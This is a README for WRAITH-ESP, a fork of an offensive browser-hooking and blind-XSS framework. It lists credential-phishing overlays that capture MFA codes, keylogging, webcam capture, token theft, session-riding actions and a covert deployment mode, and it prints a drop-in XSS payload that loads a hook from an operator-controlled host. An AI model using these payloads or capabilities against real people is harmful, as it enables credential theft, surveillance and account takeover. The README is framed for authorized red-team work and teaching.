# WRAITH-ESP — extended browser hook framework

> **Fork of [Arcanum-Sec/wraith](https://github.com/Arcanum-Sec/wraith)** with
> additional recon modules, covert deployment tooling, and engagement-hardening
> features. See [What this fork adds](#what-this-fork-adds) below.

**A modern, standalone browser-hooking framework for red teams, security
researchers, and educators — a clean-room successor to BeEF and the blind-XSS
callback tools we live in.**

> **FOR AUTHORIZED SECURITY TESTING, RESEARCH & EDUCATION ONLY.** WRAITH is an
> offensive-security tool for demonstrating and testing phishing /
> man-in-the-browser / blind-XSS tradecraft. Only use it against systems and
> people you have **explicit authorization** to test. You are responsible for how
> you use it.

![WRAITH operator console](docs/screenshots/operator-console.png)

---

## What this fork adds

WRAITH-ESP builds on the upstream [Arcanum-Sec/wraith 1.0.0](https://github.com/Arcanum-Sec/wraith)
release with:

**New recon modules** (not in upstream):
- `modules/fingerprint.js` — browser fingerprinting (canvas, WebGL, fonts, audio, UA Client Hints, WebGPU)
- `modules/device.js` — device recon (geo, clipboard, WebRTC IPs, netinfo, battery, permission states)
- `modules/forms.js` — form capture (snapshot + live value stream + dynamic-field watch)
- `modules/media.js` — media enumeration (webcam photo, MediaRecorder clip, device list)
- `modules/keylog.js` — DOM keylogging on the real page (modifiers + field context)

**Covert deployment kit:**
- `deploy/COVERT.md` — guide to running a public-but-hidden instance (TLS on 443, neutral root, no classroom routes)
- `deploy/nginx-wraith.conf` — production nginx reverse-proxy config

**Engagement hardening:**
- `WRAITH_COVERT` mode — serves a neutral root page, unmounts `/demo` + `/lab`
- Beacon + stable victim identity across navigations
- Storage exfiltration in Page Capture
- Page Mirror write support (POST/PATCH/DELETE through the hooked browser)
- One-click operator console export (JSON engagement, CSV credentials)

---

## Why WRAITH exists

*The following is from the upstream project's authors at [Arcanum](https://arcanum-sec.com).*

Over the course of their work at **Arcanum**, the team kept reaching for two different
kinds of tooling and wishing they were one thing.

On one side was **BeEF** — the Browser Exploitation Framework — for the classic
*hook a browser, then work from inside its session* workflow: keylog a fake login,
recon the local network, push a module at a live victim. It's the tool they used to
make man-in-the-browser real to people. But it's showing its age, big chunks of it
are unreliable in today's browsers, and the social-engineering overlays look like
logins from a decade ago.

On the other side were our favorite **blind-XSS callback frameworks** (XSS Hunter,
ezXSS): drop a payload into a field, and the instant it fires somewhere you can't
see, it calls home with the loot — origin, cookies, DOM, a screenshot.

What was increasingly needed — especially as more targets became **AI
application ecosystems**, where untrusted text flows through agents, tool outputs,
admin review queues, and support consoles, and *fires JavaScript in places nobody
is watching* — was a single framework that did **both**: the interactive,
persistent post-exploitation control of a BeEF hook, **and** the fire-and-forget
blind-XSS callback loot, in one payload that's reliable in current browsers and
looks like today's real login screens.

So they built **WRAITH**.

## Heads up: this is a work in progress

WRAITH is released **early, and on purpose** — rough edges and bugs are expected.
Some modules are more battle-tested than others, and browser behavior shifts
constantly (see the network-scan notes below).

- **Upstream issues** (core framework): [Arcanum-Sec/wraith/issues](https://github.com/Arcanum-Sec/wraith/issues)
- **Fork-specific issues** (ESP modules, covert deployment): [ryan5hanahan/wraith-esp/issues](https://github.com/ryan5hanahan/wraith-esp/issues)

---

## Quick start (Docker)

The fastest path. You need Docker + Docker Compose.

```bash
git clone https://github.com/ryan5hanahan/wraith-esp
cd wraith-esp
./setup.sh
```

`setup.sh` walks you through everything:

1. **Detects your public IP** (or lets you enter a domain / custom host) so every
   hook and payload URL is minted with *your* address.
2. Has you **set an operator username + password** for the console login.
3. Generates the session-signing secret, writes a gitignored `.env` (chmod 600),
   and **builds + starts the container**.
4. Prints your live URLs and a **drop-in XSS payload** at the end:

```
  Operator console : http://YOUR_IP:8090/operator/
  Login page       : http://YOUR_IP:8090/login   (user "operator")
  Demo victim page : http://YOUR_IP:8090/demo/
  Hook payload     : http://YOUR_IP:8090/hook.js

  Drop-in XSS payload:
    "><script src="http://YOUR_IP:8090/hook.js"></script>
```

Manage it with standard compose commands:

```bash
docker compose logs -f      # watch it
docker compose down         # stop (keeps ./data)
./setup.sh                  # reconfigure (rotate password, change address, …)
```

Captured sessions persist in `./data/` on the host — **never** baked into the
image, **never** committed (`.env` and `data/` are gitignored).

The operator console is **login-gated** whenever an operator password is set, with
a username + password sign-in:

![Operator login](docs/screenshots/login.png)

### Run it locally without Docker (dev)

```bash
npm install
npm start
```

Then open the operator console at http://127.0.0.1:3000/operator/ and the demo
victim page at http://127.0.0.1:3000/demo/ (in a second browser/profile). On
localhost, login is disabled by default for convenience — the server **refuses**
to bind to a public interface without an operator password, so you can't
accidentally expose an open panel.

---

## Features

### Hook + operator console

`/hook.js` is a small payload. Drop it in any page you control
(`<script src="/hook.js"></script>`) or deliver it via an XSS in your target. The
instant it fires — before anything else — it drops a one-shot **image beacon**
(`GET /beacon?…`): if the victim's network blocks WebSockets but allows plain
GETs (most egress proxies), you still learn that it fired and *where*. The hook
then opens a WebSocket back to the operator, fingerprints itself (browser, OS, IP,
page, UA), auto-reconnects, and survives navigation — keeping a **stable
per-browser identity** (persisted in the page's `localStorage`, like BeEF's
`beefid`) so each page load re-attaches to the same session instead of minting a
new one. SPAs are tracked too: client-side URL changes (pushState/popstate)
report the new location. Every hooked browser shows up live in the console —
including **beacon-only** sessions (payload fired, socket never connected) —
where you pick one and drive it: the full dashboard is the hero shot at the top
of this README: hooked-browser roster (double-click a card to give a victim a
name), target detail, deploy controls, live activity feed, captured credentials,
and one-click **export** of the whole engagement (JSON) or the captured
credentials (CSV).

### Social-engineering overlays

Modernized fake-login overlays, rendered in an **isolated shadow DOM** so they
look pixel-correct on any host page and frost-blur the page behind them like a
real re-auth modal. Ships with **LinkedIn**, **Facebook**, and **Microsoft /
Office 365** (authentic three-step email → password → **MFA/OTP code**, so a
phish captures the current TOTP within its valid window alongside the password).

![LinkedIn re-auth overlay over a host page](docs/screenshots/overlay-linkedin.png)

### Live keystrokes + captured credentials

Every character the target types into an overlay streams to the console in real
time, and the submitted credentials land in **Captured Credentials** — all
persisted so nothing is lost on refresh or restart.

![Live keystrokes and captured credential](docs/screenshots/captured-credentials.png)

### Page Capture — the blind-XSS loot

The instant a browser hooks, WRAITH auto-fires **Page Capture**: exactly what a
blind-XSS framework grabs when your payload fires somewhere you can't see —
**where** it fired (origin + URL + referrer), the victim's **cookies**
(non-HttpOnly), their **web storage** (`localStorage`/`sessionStorage` — where
modern apps keep session JWTs and API keys, JS-readable even when the auth
cookie is HttpOnly), the full **DOM**, and a **screenshot**. Failures are
reported honestly, because they *are* the lesson: HttpOnly cookies never appear,
and CSP or cross-origin canvas tainting can block the screenshot.

![Page Capture blind-XSS loot](docs/screenshots/page-capture.png)

### Page Mirror — go beyond the screenshot 🆕

**This is where WRAITH goes further than the tools it replaces.** When you land a
blind XSS or a hook in a page, most frameworks stop at a **screenshot and a dump
of raw HTML** — you can see *where* your payload fired, but you can't actually *do*
anything with it.

WRAITH's **Page Mirror** turns that dead-end loot into a **live, navigable view of
the application**. Open the hooked page as a real, rendered browser view inside the
operator console — then **click links and move through the app visually**, just
like the victim would.

![Page Mirror — a live, clickable view of the hooked page](docs/screenshots/page-mirror.png)

The key: **every navigation is fetched *through the hooked browser***, so it rides
the victim's session and same-origin trust. Any page, endpoint, or feature the
victim's session can reach, **you can reach too** — including pages gated behind an
authenticated session cookie you never see (and, being HttpOnly, could never steal
outright). The mirror is not read-only: set a request **method + body** in the
mirror bar and the fetched page becomes an **in-session action** — POST, PATCH,
DELETE — performed by the victim's own browser with their own credentials.

In the example below, we start on a support-agent's ticket queue and click
straight through to an internal **Credential Vault** — a page that only resolves
inside an authenticated agent session. No credentials phished, no cookie stolen:
we simply rode the victim's session to it.

![Page Mirror reaching a session-gated vault through the victim](docs/screenshots/page-mirror-vault.png)

> Cross-origin reads still fail by design (the Same-Origin Policy holds) — the
> mirror's reach is exactly the victim's reach, no more, no less. That boundary is
> itself part of the lesson.

### Blind-XSS payload catalog

An XSS-Hunter-style catalog of ready-to-fire injection strings for every context
(HTML, attribute breakout, tag-close, event handlers, JS context, `javascript:`
URIs, jQuery), each auto-filled with **your** hook URL and one-click copyable.

![Blind-XSS payload catalog](docs/screenshots/payload-catalog.png)

### Local / localhost network scan

Uses the hooked browser as a proxy to fingerprint the victim's **local** services.
It's a **timing side-channel**, rebuilt for current browsers — the reliable default
is a *calibrated* `127.0.0.1` scan using **two independent primitives** (fetch- and
WebSocket-timing, the literal eBay `check.js` method). LAN modes are included but
honestly labeled, because Chrome 142+ Local Network Access now gates them (see
[below](#about-the-network-scan-read-before-you-demo-it)).

### Built-in practice lab

A deliberately vulnerable "support desk" at `/lab` with a stored-XSS sink, so you
can demo the whole chain end to end, same-origin: submit a malicious ticket → an
"agent" reviews the queue and the payload fires (the blind-XSS moment) → Page
Mirror the hooked agent and pull the session-gated vault, or just read the
agent's **Web Storage** from Page Capture: the console plants a session token in
`localStorage` that the HttpOnly cookie can't protect. Intentionally insecure by
design, with planted flags.

![The built-in vulnerable practice lab](docs/screenshots/practice-lab.png)

---

## Teaching blind XSS on this platform

The hook fires the moment it loads, exactly like a blind-XSS payload dropped into a
stored field that later renders in some admin/support/log/agent context you can't
see. Lessons surfaced right in the data:

- **Cookies are JS-readable only.** HttpOnly cookies never appear, which is the
  whole point of HttpOnly — and exactly why Page Mirror's *ride the session*
  approach matters more than *steal the cookie*.
- **Screenshots are best-effort.** html2canvas can be blocked by **CSP**, and
  **cross-origin images taint the canvas** so it can't be exported. Those failures
  are reported honestly instead of hidden.
- **Origin + referrer tell you where you landed**, which for blind XSS is the
  entire question ("where did my payload execute?").
- **Web storage is the modern session.** Modern apps put the session JWT in
  `localStorage` (JS-readable) while the cookie stays HttpOnly — Page Capture
  lifts the token even though the cookie is invisible, which is why "ride the
  session" and "steal the token" now go hand in hand.

For an offline lab, self-host html2canvas — see `public/vendor/README.md`.

## About the network scan (read before you demo it)

JavaScript cannot read cross-origin responses, but it can start a request and watch
how it fails and how fast, which leaks port state. The module was rebuilt around
what works in **current browsers (2025–2026)**, because the old BeEF-era LAN sweep
is now dead.

**The modern reality:** Chrome 142+ (Oct 2025) shipped **Local Network Access
(LNA)**, which gates requests to private ranges (10.x / 172.16.x / **192.168.x**)
behind a permission prompt. A blind LAN sweep no longer reaches the wire. But
**loopback (127.0.0.1) is still reachable**, and scanning it is the real-world
attack — eBay, Best Buy, and others were caught port-scanning visitors' localhost
to fingerprint local services and remote-access tools.

So the module has three modes:

- **This machine (localhost)** — the **reliable default**. A *calibrated*
  `127.0.0.1` scan that probes each port with fetch-timing **and** WebSocket-timing,
  learns this machine's RST baseline first, then flags anything that resolves,
  hangs, or runs slower as **OPEN**, labels the likely service, and shows whether
  **fetch**, **ws**, or **both** agreed. Works in Chrome **and** Firefox today.
- **LAN host** — scan one private IP. Works only if the browser lets it through;
  Chrome 142+ will usually block it (the module detects this and says so).
- **Discover LAN hosts** — subnet sweep. Mostly LNA-blocked now; kept to *show* the
  block as the lesson.

## How it maps to BeEF (for the lecture)

| BeEF | WRAITH |
|---|---|
| `hook.js` + XHR polling | `public/hook.js` + WebSocket (live, reliable) + one-shot image beacon (fires proof over plain GET when WS is blocked) |
| `beefid` (per-browser identity) | `wraith_id` in `localStorage` — stable across navigations, beacon carries it too |
| Ruby server + RESTful API | `server.js` (Node + `ws`) |
| Online/offline browsers panel | Operator console "Hooked Browsers" |
| Pretty Theft module | overlay `modules/*.js` (modern LinkedIn/Facebook/Microsoft) |
| Network discovery / port scanner | `modules/portscan.js` (calibrated, current-browser) |
| `camera` / `audio` plugins (2015 getUserMedia) | `modules/media.js` (webcam photo + MediaRecorder clip + device enumeration) |
| `get_geo` + `get_clipboard` + `get_localip` + `battery` + `get_notifications` (five plugins) | `modules/device.js` (one honest report: geo, clipboard, WebRTC IPs, netinfo, battery, permission states) |
| *(no equivalent — UA sniffing only)* | `modules/fingerprint.js` (canvas, WebGL, fonts, audio, UA Client Hints, WebGPU) |
| Form grab (static snapshot) | `modules/forms.js` (snapshot + live value stream + dynamic-field watch) |
| Keylog (own overlays only) | `modules/keylog.js` (DOM keys on the real page, modifiers + field) |
| Command results | Live keystrokes + Captured Credentials + Scan Results |
| *(no equivalent)* | **Page Capture** (blind-XSS loot: where/cookies/**web storage**/DOM/screenshot) + **Page Mirror** (navigate **and drive** the app) |

## "How is this different from blind XSS, Evilginx, or EvilGoPhish?"

These tools live at **different stages of the attack** and abuse **different trust
contexts**. They're complementary, and they chain together.

| | WRAITH / BeEF | Blind-XSS frameworks (XSS Hunter, ezXSS) | AiTM proxies (Evilginx, EvilGoPhish, Modlishka) |
|---|---|---|---|
| What it is | Man-in-the-browser **post-exploitation** C2 (+ blind-XSS loot) | XSS **detection + proof** with one-shot recon | **Adversary-in-the-middle** reverse proxy |
| Prerequisite | You already have **JS running in the page** | Same: your payload executes somewhere you can't see | Victim **clicks a link and logs in** on your lookalike domain |
| Origin it abuses | The victim's **real session / real origin** | The vulnerable app's origin | A **separate attacker domain** proxying the real site |
| What you capture | Creds + keystrokes + recon + blind-XSS loot **+ web storage (session JWTs) + navigate and drive the app via Page Mirror** | "It fired, and here": DOM, cookies, screenshot, origin | Real creds **and the post-MFA session token** |
| Beats MFA? | **No** — you phished the credential **plus the current OTP code** (usable inside its window), not an origin-bound session | Only if it rides a live authed session in-page | **Yes** — stealing the post-auth session cookie is the point |

The honest distinction to teach: our overlay phish harvests **what the user
types** — it does **not** capture a real session or beat MFA. That's exactly why
it's a great contrast, and why the industry moved to **phishing-resistant,
origin-bound auth (FIDO2 / WebAuthn / passkeys)**. A realistic kill chain uses all
three: blind XSS finds and delivers code execution, a WRAITH hook gives interactive
in-session control (and, via Page Mirror, reaches app functionality directly), and
a redirect can funnel the victim into an Evilginx flow for a real MFA-passed
session.

## Configuration

Everything is env-driven; the same build runs anywhere because `hook.js` derives
its call-back URL from wherever it was served. `setup.sh` writes these into `.env`.

| Env var | Default | Purpose |
|---|---|---|
| `WRAITH_HOST` | `127.0.0.1` | bind interface (`0.0.0.0` to expose; forced in Docker) |
| `WRAITH_PORT` | `3000` | HTTP + WebSocket port (`setup.sh` defaults to `8090`) |
| `WRAITH_PUBLIC_URL` | *(derived)* | your IP/domain, used to print correct hook URLs |
| `WRAITH_OP_USER` | *(empty)* | operator login username (optional; `setup.sh` sets one) |
| `WRAITH_OP_PASSWORD` | *(empty)* | operator login password; **required** to bind publicly |
| `WRAITH_SECRET` | *(random/boot)* | signs session cookies; set it to keep logins across restarts |
| `WRAITH_SESSION_HOURS` | `12` | operator session lifetime |
| `WRAITH_AUTOCAPTURE` | `1` | auto-fire Page Capture on hook (`0` = manual, BeEF-style) |
| `WRAITH_BEACON` | `1` | record the hook's one-shot image beacon (`0` = route exists, nothing stored) |
| `WRAITH_COVERT` | `0` | public-but-hidden instance: neutral root page, no `/demo` or `/lab` (see [deploy/COVERT.md](deploy/COVERT.md)) |

A signed HttpOnly session cookie covers both the panel and the live WebSocket.
**Scripted** operators (no browser) pass the password in the
`Sec-WebSocket-Protocol` header — `new WebSocket(url, ['wraith-key',
encodeURIComponent(password)])`, so it never lands in the request line / access log
(a legacy
`/ws/operator?key=…` query channel also works but does log the password; see
[deploy/COVERT.md](deploy/COVERT.md)). The hook payload, demo page, and `/ws/hook`
channel stay public so victims can reach them. As a fail-safe, the server
**refuses to bind to a public interface** unless a password is set.

For a **public-but-hidden (covert)** instance — TLS on 443, neutral root page,
classroom routes off — see [deploy/COVERT.md](deploy/COVERT.md).

For a bare-metal / systemd deployment instead of Docker, see
[deploy/DEPLOY.md](deploy/DEPLOY.md).

## Files

```
server.js            C2 server (HTTP + WS, two roles by path)
config.js            env-driven config
store.js             durable session/loot store (data/sessions.json)
lab.js               deliberately-vulnerable practice lab (/lab)
public/hook.js       the payload
public/demo/         innocuous "victim" landing page
public/operator/     operator console (GUI + payload catalog)
modules/             capture.js fingerprint.js media.js device.js forms.js keylog.js portscan.js + overlays + registry
public/vendor/       optional self-hosted libs (html2canvas for offline screenshots)
setup.sh             interactive Docker installer
Dockerfile           / docker-compose.yml
deploy/              bare-metal systemd, nginx TLS front + covert runbook
docs/screenshots/    images used in this README
```

## License & attribution

The original WRAITH framework is **© 2026 Arcanum Information Security**, released
under the [Apache License 2.0](LICENSE). See [NOTICE](NOTICE).

This fork (WRAITH-ESP) contains modifications by
[@ryan5hanahan](https://github.com/ryan5hanahan). Changes from the upstream
1.0.0 release are described in [What this fork adds](#what-this-fork-adds) above,
per Apache-2.0 §4.

Original project by Arcanum — <https://arcanum-sec.com>
